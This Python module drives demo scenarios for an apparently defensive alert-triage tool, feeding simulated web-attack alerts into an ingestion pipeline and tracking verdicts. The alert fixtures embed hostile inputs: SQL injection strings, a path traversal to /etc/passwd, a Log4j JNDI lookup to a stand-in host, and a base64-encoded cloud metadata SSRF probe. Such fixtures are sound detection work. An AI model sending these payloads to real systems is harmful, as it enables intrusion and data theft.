"""Interactive product-led Demo Runner with 3 built-in SecAlertBench scenarios."""

from __future__ import annotations

import asyncio
import time
import uuid
from datetime import datetime, timezone
from typing import Any, Callable

from app.db import count_demo_alerts, delete_demo_data, get_latest_demo_run, save_demo_run

DEMO_SCENARIOS: dict[str, dict[str, Any]] = {
    "web_intrusion_campaign": {
        "id": "web_intrusion_campaign",
        "title": "Web Intrusion Campaign",
        "subtitle": "4-step multi-stage attack from 203.0.113.45 correlating into one kill-chain incident.",
        "steps": [
            {
                "label": "Sensitive File / Credential Recon (GET /.env)",
                "payload": {
                    "rule_name": "Sensitive File / Admin Probing",
                    "attack_type": "Sensitive File / Info Exposure",
                    "method": "GET",
                    "proto": "http",
                    "uri": "/.env",
                    "sip": "203.0.113.45",
                    "dip": "10.0.1.15",
                    "dport": "443",
                    "sport": "41012",
                    "rsp_status": "404",
                    "kill_chain_all": "侦查:0x01000000",
                },
            },
            {
                "label": "SQL Injection Probe (GET /api/login)",
                "payload": {
                    "rule_name": "SQL Injection Probe",
                    "attack_type": "SQL Injection",
                    "method": "GET",
                    "proto": "http",
                    "uri": "/api/login",
                    "parameter": "user=admin' OR 1=1--",
                    "sip": "203.0.113.45",
                    "dip": "10.0.1.15",
                    "dport": "443",
                    "sport": "41018",
                    "rsp_status": "200",
                    "kill_chain_all": "入侵:0x02000000",
                },
            },
            {
                "label": "Path Traversal / LFI Probe (GET /download)",
                "payload": {
                    "rule_name": "Path Traversal / LFI Probe",
                    "attack_type": "Directory Traversal",
                    "method": "GET",
                    "proto": "http",
                    "uri": "/download",
                    "parameter": "file=../../etc/passwd",
                    "sip": "203.0.113.45",
                    "dip": "10.0.1.15",
                    "dport": "443",
                    "sport": "41024",
                    "rsp_status": "403",
                    "kill_chain_all": "入侵:0x02000000",
                },
            },
            {
                "label": "Log4j2 JNDI RCE Attempt (POST /)",
                "payload": {
                    "rule_name": "Apache Log4j2 JNDI Probe",
                    "attack_type": "Code Execution",
                    "method": "POST",
                    "proto": "http",
                    "uri": "/",
                    "sip": "203.0.113.45",
                    "dip": "10.0.1.15",
                    "dport": "443",
                    "sport": "41031",
                    "rsp_status": "400",
                    "req_header": "POST / HTTP/1.1\r\nX-Api-Version: ${jndi:ldap://example.invalid/a}",
                    "req_body": "${jndi:ldap://example.invalid/a}",
                    "kill_chain_all": "入侵:0x02000000|漏洞利用:0x02020000",
                },
            },
        ],
    },
    "noise_vs_threat": {
        "id": "noise_vs_threat",
        "title": "Noise vs. Real Threat",
        "subtitle": "Demonstrates alert-fatigue reduction across benign health checks and real SQLi.",
        "steps": [
            {
                "label": "Benign Health Check (GET /health)",
                "payload": {
                    "rule_name": "Unclassified HTTP Probe",
                    "attack_type": "",
                    "method": "GET",
                    "proto": "http",
                    "uri": "/health",
                    "sip": "127.0.0.1",
                    "dip": "127.0.0.1",
                    "dport": "8000",
                    "sport": "55012",
                    "rsp_status": "200",
                },
            },
            {
                "label": "Benign Static Asset 404 (GET /favicon.ico)",
                "payload": {
                    "rule_name": "Unclassified HTTP Probe",
                    "attack_type": "",
                    "method": "GET",
                    "proto": "http",
                    "uri": "/favicon.ico",
                    "sip": "192.0.2.18",
                    "dip": "10.0.1.10",
                    "dport": "80",
                    "sport": "52010",
                    "rsp_status": "404",
                },
            },
            {
                "label": "Admin Setup Scan (GET /wp-admin/setup-config.php)",
                "payload": {
                    "rule_name": "Sensitive File / Admin Probing",
                    "attack_type": "Sensitive File / Info Exposure",
                    "method": "GET",
                    "proto": "http",
                    "uri": "/wp-admin/setup-config.php",
                    "sip": "198.51.100.77",
                    "dip": "10.0.1.15",
                    "dport": "443",
                    "sport": "48912",
                    "rsp_status": "404",
                    "req_header": "GET /wp-admin/setup-config.php HTTP/1.1\r\nUser-Agent: nuclei",
                },
            },
            {
                "label": "Union SQL Injection Probe (GET /search)",
                "payload": {
                    "rule_name": "SQL Injection Probe",
                    "attack_type": "SQL Injection",
                    "method": "GET",
                    "proto": "http",
                    "uri": "/search",
                    "parameter": "q=1' UNION SELECT null--",
                    "sip": "198.51.100.77",
                    "dip": "10.0.1.15",
                    "dport": "443",
                    "sport": "48919",
                    "rsp_status": "200",
                    "kill_chain_all": "入侵:0x02000000",
                },
            },
        ],
    },
    "full_soc_showcase": {
        "id": "full_soc_showcase",
        "title": "Full SOC Showcase",
        "subtitle": "5-step showcase: correlated intrusion, benign noise, and ambiguous probe for Stage 3 gate.",
        "steps": [
            {
                "label": "Recon Probe (GET /.env)",
                "payload": {
                    "rule_name": "Sensitive File / Admin Probing",
                    "attack_type": "Sensitive File / Info Exposure",
                    "method": "GET",
                    "proto": "http",
                    "uri": "/.env",
                    "sip": "203.0.113.45",
                    "dip": "10.0.1.15",
                    "dport": "443",
                    "sport": "43001",
                    "rsp_status": "404",
                },
            },
            {
                "label": "Benign Internal Check (GET /health)",
                "payload": {
                    "rule_name": "Unclassified HTTP Probe",
                    "attack_type": "",
                    "method": "GET",
                    "proto": "http",
                    "uri": "/health",
                    "sip": "127.0.0.1",
                    "dip": "127.0.0.1",
                    "dport": "8000",
                    "sport": "55100",
                    "rsp_status": "200",
                },
            },
            {
                "label": "SQL Injection Probe (GET /api/login)",
                "payload": {
                    "rule_name": "SQL Injection Probe",
                    "attack_type": "SQL Injection",
                    "method": "GET",
                    "proto": "http",
                    "uri": "/api/login",
                    "parameter": "user=admin' OR 1=1--",
                    "sip": "203.0.113.45",
                    "dip": "10.0.1.15",
                    "dport": "443",
                    "sport": "43005",
                    "rsp_status": "200",
                    "kill_chain_all": "入侵:0x02000000",
                },
            },
            {
                "label": "Obfuscated / Ambiguous Proxy Probe (POST /api/v1/proxy)",
                "payload": {
                    "rule_name": "Unclassified HTTP Probe",
                    "attack_type": "",
                    "method": "POST",
                    "proto": "http",
                    "uri": "/api/v1/proxy",
                    "parameter": "target=aHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhLw==",
                    "sip": "198.51.100.77",
                    "dip": "10.0.1.20",
                    "dport": "443",
                    "sport": "49200",
                    "rsp_status": "400",
                    "req_body": "payload=aHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhLw==",
                },
            },
            {
                "label": "Log4j2 JNDI RCE Attempt (POST /)",
                "payload": {
                    "rule_name": "Apache Log4j2 JNDI Probe",
                    "attack_type": "Code Execution",
                    "method": "POST",
                    "proto": "http",
                    "uri": "/",
                    "sip": "203.0.113.45",
                    "dip": "10.0.1.15",
                    "dport": "443",
                    "sport": "43012",
                    "rsp_status": "400",
                    "req_body": "${jndi:ldap://example.invalid/a}",
                    "kill_chain_all": "入侵:0x02000000|漏洞利用:0x02020000",
                },
            },
        ],
    },
}


class DemoRunnerManager:
    """Single-active-run async demo coordinator."""

    def __init__(self) -> None:
        self._lock = asyncio.Lock()
        self._stop_requested = False
        self._active_task: asyncio.Task[None] | None = None
        self._state: dict[str, Any] | None = None

    def list_scenarios(self) -> list[dict[str, Any]]:
        return [
            {
                "id": s["id"],
                "title": s["title"],
                "subtitle": s["subtitle"],
                "step_count": len(s["steps"]),
                "preview_labels": [st["label"] for st in s["steps"]],
            }
            for s in DEMO_SCENARIOS.values()
        ]

    def get_status(self) -> dict[str, Any]:
        state = self._state or get_latest_demo_run()
        demo_count = count_demo_alerts()
        if not state:
            return {
                "status": "idle",
                "run_id": None,
                "scenario_id": None,
                "notify_discord": False,
                "current_step": 0,
                "total_steps": 0,
                "steps": [],
                "primary_incident_id": None,
                "started_at": None,
                "finished_at": None,
                "demo_alert_count": demo_count,
            }
        return {**state, "demo_alert_count": demo_count}

    def is_running(self) -> bool:
        return bool(self._state and self._state.get("status") == "running")

    async def start(
        self,
        *,
        scenario_id: str,
        interval_sec: float,
        notify_discord: bool,
        ingest_fn: Callable[..., dict[str, Any]],
        incidents_fn: Callable[[], list[dict[str, Any]]],
    ) -> dict[str, Any]:
        if scenario_id not in DEMO_SCENARIOS:
            raise ValueError(f"Unknown scenario_id: {scenario_id}")

        async with self._lock:
            if self.is_running():
                raise RuntimeError("A demo run is already in progress.")

            scenario = DEMO_SCENARIOS[scenario_id]
            run_id = f"DEMO-{uuid.uuid4().hex[:8]}"
            now = datetime.now(timezone.utc).isoformat()
            steps_state = [
                {
                    "index": idx,
                    "label": st["label"],
                    "sip": st["payload"].get("sip", "unknown"),
                    "status": "pending",
                    "alert_id": None,
                    "verdict": None,
                    "mitre": [],
                    "latency_ms": None,
                    "error": None,
                }
                for idx, st in enumerate(scenario["steps"])
            ]

            self._stop_requested = False
            self._state = {
                "status": "running",
                "run_id": run_id,
                "scenario_id": scenario_id,
                "notify_discord": notify_discord,
                "current_step": 0,
                "total_steps": len(steps_state),
                "steps": steps_state,
                "primary_incident_id": None,
                "started_at": now,
                "finished_at": None,
            }
            save_demo_run(self._state)

            self._active_task = asyncio.create_task(
                self._execute_run(
                    scenario=scenario,
                    interval_sec=interval_sec,
                    notify_discord=notify_discord,
                    run_id=run_id,
                    ingest_fn=ingest_fn,
                    incidents_fn=incidents_fn,
                )
            )
            return self.get_status()

    async def _execute_run(
        self,
        *,
        scenario: dict[str, Any],
        interval_sec: float,
        notify_discord: bool,
        run_id: str,
        ingest_fn: Callable[..., dict[str, Any]],
        incidents_fn: Callable[[], list[dict[str, Any]]],
    ) -> None:
        assert self._state is not None
        steps = scenario["steps"]

        for idx, step in enumerate(steps):
            if self._stop_requested:
                break

            self._state["current_step"] = idx + 1
            self._state["steps"][idx]["status"] = "running"
            save_demo_run(self._state)

            t0 = time.perf_counter()
            try:
                res = await asyncio.to_thread(
                    ingest_fn,
                    body=dict(step["payload"]),
                    auto_triage=True,
                    is_demo=True,
                    demo_run_id=run_id,
                    force_dry_run=not notify_discord,
                )
                elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 1)
                alert = res.get("alert") or {}
                triage = res.get("triage") or {}
                mitre = [
                    m.get("technique_id", "")
                    for m in (alert.get("mitre_techniques") or [])
                    if m.get("technique_id")
                ]

                self._state["steps"][idx].update(
                    {
                        "status": "completed",
                        "alert_id": alert.get("alert_id"),
                        "verdict": triage.get("verdict"),
                        "mitre": mitre,
                        "latency_ms": elapsed_ms,
                        "error": None,
                    }
                )
            except Exception as exc:  # noqa: BLE001
                elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 1)
                self._state["steps"][idx].update(
                    {
                        "status": "error",
                        "latency_ms": elapsed_ms,
                        "error": f"{type(exc).__name__}: {exc}",
                    }
                )

            save_demo_run(self._state)

            if self._stop_requested:
                break
            if idx < len(steps) - 1 and interval_sec > 0:
                await asyncio.sleep(interval_sec)

        # Resolve primary_incident_id from correlated incidents
        try:
            incidents = await asyncio.to_thread(incidents_fn)
            demo_incidents = [
                inc for inc in incidents if inc.get("is_demo")
            ]
            if demo_incidents:
                best = max(demo_incidents, key=lambda i: i.get("alert_count", 0))
                self._state["primary_incident_id"] = best.get("incident_id")
        except Exception:
            pass

        self._state["status"] = "stopped" if self._stop_requested else "completed"
        self._state["finished_at"] = datetime.now(timezone.utc).isoformat()
        save_demo_run(self._state)

    def stop(self) -> dict[str, Any]:
        if self.is_running():
            self._stop_requested = True
        return self.get_status()

    def reset(self) -> int:
        if self.is_running():
            self._stop_requested = True
        removed = delete_demo_data()
        self._state = None
        return removed


demo_runner = DemoRunnerManager()

